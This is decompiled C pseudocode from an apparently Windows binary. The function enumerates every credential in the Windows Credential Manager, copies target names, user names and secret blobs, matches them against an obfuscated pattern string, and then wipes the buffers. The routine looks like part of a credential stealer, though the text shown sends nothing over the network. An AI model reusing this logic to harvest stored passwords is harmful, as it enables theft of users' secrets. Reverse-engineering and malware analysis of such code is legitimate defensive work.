void *sub_1025EF90()
{
  _DWORD *v0; // eax
  void *v1; // edi
  _DWORD *v3; // eax
  _DWORD *v4; // esi
  BOOL v5; // eax
  PCREDENTIALW *v6; // edx
  DWORD v7; // ebx
  DWORD v8; // esi
  int v9; // edi
  LPWSTR TargetName; // ecx
  __int16 v11; // ax
  _DWORD *v12; // ebx
  PCREDENTIALW v13; // eax
  int CredentialBlob; // edx
  _WORD *v15; // eax
  unsigned int v16; // ebx
  const unsigned __int16 **v17; // eax
  _DWORD *v18; // ecx
  int v19; // eax
  int v20; // esi
  wchar_t *v21; // eax
  _DWORD *v22; // ecx
  int v23; // eax
  int v24; // esi
  wchar_t *v25; // eax
  _DWORD *v26; // ecx
  int v27; // eax
  int v28; // esi
  wchar_t *v29; // eax
  unsigned int v30; // ebx
  int v31; // esi
  __int16 *v32; // ecx
  __int16 v33; // ax
  void *v34; // edx
  char *v35; // ecx
  __int16 v36; // ax
  void *v37; // edx
  char *v38; // ecx
  __int16 v39; // ax
  _WORD *v40; // [esp+4h] [ebp-14h]
  const unsigned __int16 **v41; // [esp+4h] [ebp-14h]
  DWORD Count; // [esp+8h] [ebp-10h] BYREF
  _DWORD *v43; // [esp+Ch] [ebp-Ch]
  PCREDENTIALW *Credential; // [esp+10h] [ebp-8h] BYREF
  void *Block; // [esp+14h] [ebp-4h] BYREF

  v0 = malloc(0x10u);
  v1 = v0;
  Block = v0;
  if ( v0 == nullptr )
    return nullptr;
  if ( sub_10235970(v0) == 0 )
  {
    free(v1);
    return nullptr;
  }
  v3 = malloc(0x10u);
  v4 = v3;
  v43 = v3;
  if ( v3 != nullptr )
  {
    if ( sub_10235970(v3) != 0 )
    {
      Credential = nullptr;
      Count = 0;
      v5 = CredEnumerateW(nullptr, 0, &Count, &Credential);
      v6 = Credential;
      if ( !v5 || Credential != nullptr )
      {
        v7 = Count;
        v8 = 0;
        if ( Count != 0 )
        {
          v9 = (int)v43;
          do
          {
            TargetName = v6[v8]->TargetName;
            if ( TargetName != nullptr )
            {
              v40 = TargetName + 1;
              do
                v11 = *TargetName++;
              while ( v11 != 0 );
              if ( TargetName - v40 != 0 )
              {
                v12 = malloc(0x10u);
                *v12 = _wcsdup(Credential[v8]->TargetName);
                v12[1] = _wcsdup(Credential[v8]->UserName);
                v13 = Credential[v8];
                CredentialBlob = (int)v13->CredentialBlob;
                if ( CredentialBlob != 0 )
                  v15 = sub_10239010(
                          CredentialBlob,
                          (unsigned int)&v13->CredentialBlob[strlen((const char *)v13->CredentialBlob)
                                                           + 1
                                                           - CredentialBlob]);
                else
                  v15 = nullptr;
                v12[2] = v15;
                v12[3] = Credential[v8]->CredentialBlobSize;
                sub_102353C0(v9, (int)v12);
                v6 = Credential;
                v7 = Count;
              }
            }
            ++v8;
          }
          while ( v8 < v7 );
          v1 = Block;
        }
        CredFree(v6);
        v4 = v43;
      }
    }
    if ( v4[1] != 0 )
    {
      v16 = 0;
      do
      {
        v17 = *(const unsigned __int16 ***)(*v4 + 4 * v16);
        Block = nullptr;
        v41 = v17;
        if ( sub_10239B30(
               (rsize_t)L"Vh6wH6W964V5&$F&U[VU6Q'z sZ S+ 0FVU6Q'z sZ S+ 0F&U5Vh6wH6WT@l$aL$AP\"",
               v17[1],
               (int *)&Block) != -1 )
        {
          v18 = Block;
          if ( Block != nullptr )
          {
            v19 = *((_DWORD *)Block + 1);
            if ( v19 != 0 )
            {
              v20 = 0;
              if ( v19 > 0 )
              {
                do
                {
                  if ( *(_DWORD *)(*v18 + 4 * v20) != 0 )
                  {
                    v21 = _wcsdup(*(const wchar_t **)(*v18 + 4 * v20));
                    sub_102353C0((int)v1, (int)v21);
                    v18 = Block;
                  }
                  ++v20;
                }
                while ( v20 < v18[1] );
              }
              sub_10235710((int)v18, 1);
              if ( Block != nullptr )
              {
                free(Block);
                Block = nullptr;
              }
            }
          }
        }
        if ( sub_10239B30(
               (rsize_t)L"Vh6wH6W964V5&$F&U[VU6Q'z sZ S+ 0FVU6Q'z sZ S+ 0F&U5Vh6wH6WT@l$aL$AP\"",
               *v41,
               (int *)&Block) != -1 )
        {
          v22 = Block;
          if ( Block != nullptr )
          {
            v23 = *((_DWORD *)Block + 1);
            if ( v23 != 0 )
            {
              v24 = 0;
              if ( v23 > 0 )
              {
                do
                {
                  if ( *(_DWORD *)(*v22 + 4 * v24) != 0 )
                  {
                    v25 = _wcsdup(*(const wchar_t **)(*v22 + 4 * v24));
                    sub_102353C0((int)v1, (int)v25);
                    v22 = Block;
                  }
                  ++v24;
                }
                while ( v24 < v22[1] );
              }
              sub_10235710((int)v22, 1);
              if ( Block != nullptr )
              {
                free(Block);
                Block = nullptr;
              }
            }
          }
        }
        if ( sub_10239B30(
               (rsize_t)L"Vh6wH6W964V5&$F&U[VU6Q'z sZ S+ 0FVU6Q'z sZ S+ 0F&U5Vh6wH6WT@l$aL$AP\"",
               v41[2],
               (int *)&Block) != -1 )
        {
          v26 = Block;
          if ( Block != nullptr )
          {
            v27 = *((_DWORD *)Block + 1);
            if ( v27 != 0 )
            {
              v28 = 0;
              if ( v27 > 0 )
              {
                do
                {
                  if ( *(_DWORD *)(*v26 + 4 * v28) != 0 )
                  {
                    v29 = _wcsdup(*(const wchar_t **)(*v26 + 4 * v28));
                    sub_102353C0((int)v1, (int)v29);
                    v26 = Block;
                  }
                  ++v28;
                }
                while ( v28 < v26[1] );
              }
              sub_10235710((int)v26, 1);
              if ( Block != nullptr )
              {
                free(Block);
                Block = nullptr;
              }
            }
          }
        }
        v4 = v43;
        ++v16;
      }
      while ( v16 < v43[1] );
    }
    if ( sub_10235A60((int)v4) )
    {
      v30 = 0;
      if ( v4[1] != 0 )
      {
        do
        {
          v31 = *(_DWORD *)(*v4 + 4 * v30);
          if ( *(_DWORD *)v31 != 0 )
          {
            v32 = *(__int16 **)v31;
            do
              v33 = *v32++;
            while ( v33 != 0 );
            memset(*(void **)v31, 0, 2 * (((int)v32 - *(_DWORD *)v31 - 2) >> 1));
            free(*(void **)v31);
            *(_DWORD *)v31 = 0;
          }
          v34 = *(void **)(v31 + 4);
          if ( v34 != nullptr )
          {
            v35 = *(char **)(v31 + 4);
            do
            {
              v36 = *(_WORD *)v35;
              v35 += 2;
            }
            while ( v36 != 0 );
            memset(v34, 0, 2 * ((v35 - ((_BYTE *)v34 + 2)) >> 1));
            free(*(void **)(v31 + 4));
            *(_DWORD *)(v31 + 4) = 0;
          }
          v37 = *(void **)(v31 + 8);
          if ( v37 != nullptr )
          {
            v38 = *(char **)(v31 + 8);
            do
            {
              v39 = *(_WORD *)v38;
              v38 += 2;
            }
            while ( v39 != 0 );
            memset(v37, 0, 2 * ((v38 - ((_BYTE *)v37 + 2)) >> 1));
            free(*(void **)(v31 + 8));
            *(_DWORD *)(v31 + 8) = 0;
          }
          *(_DWORD *)(v31 + 12) = 0;
          ++v30;
          v4 = v43;
        }
        while ( v30 < v43[1] );
      }
      sub_10235710((int)v4, 1);
      free(v4);
    }
  }
  return v1;
}
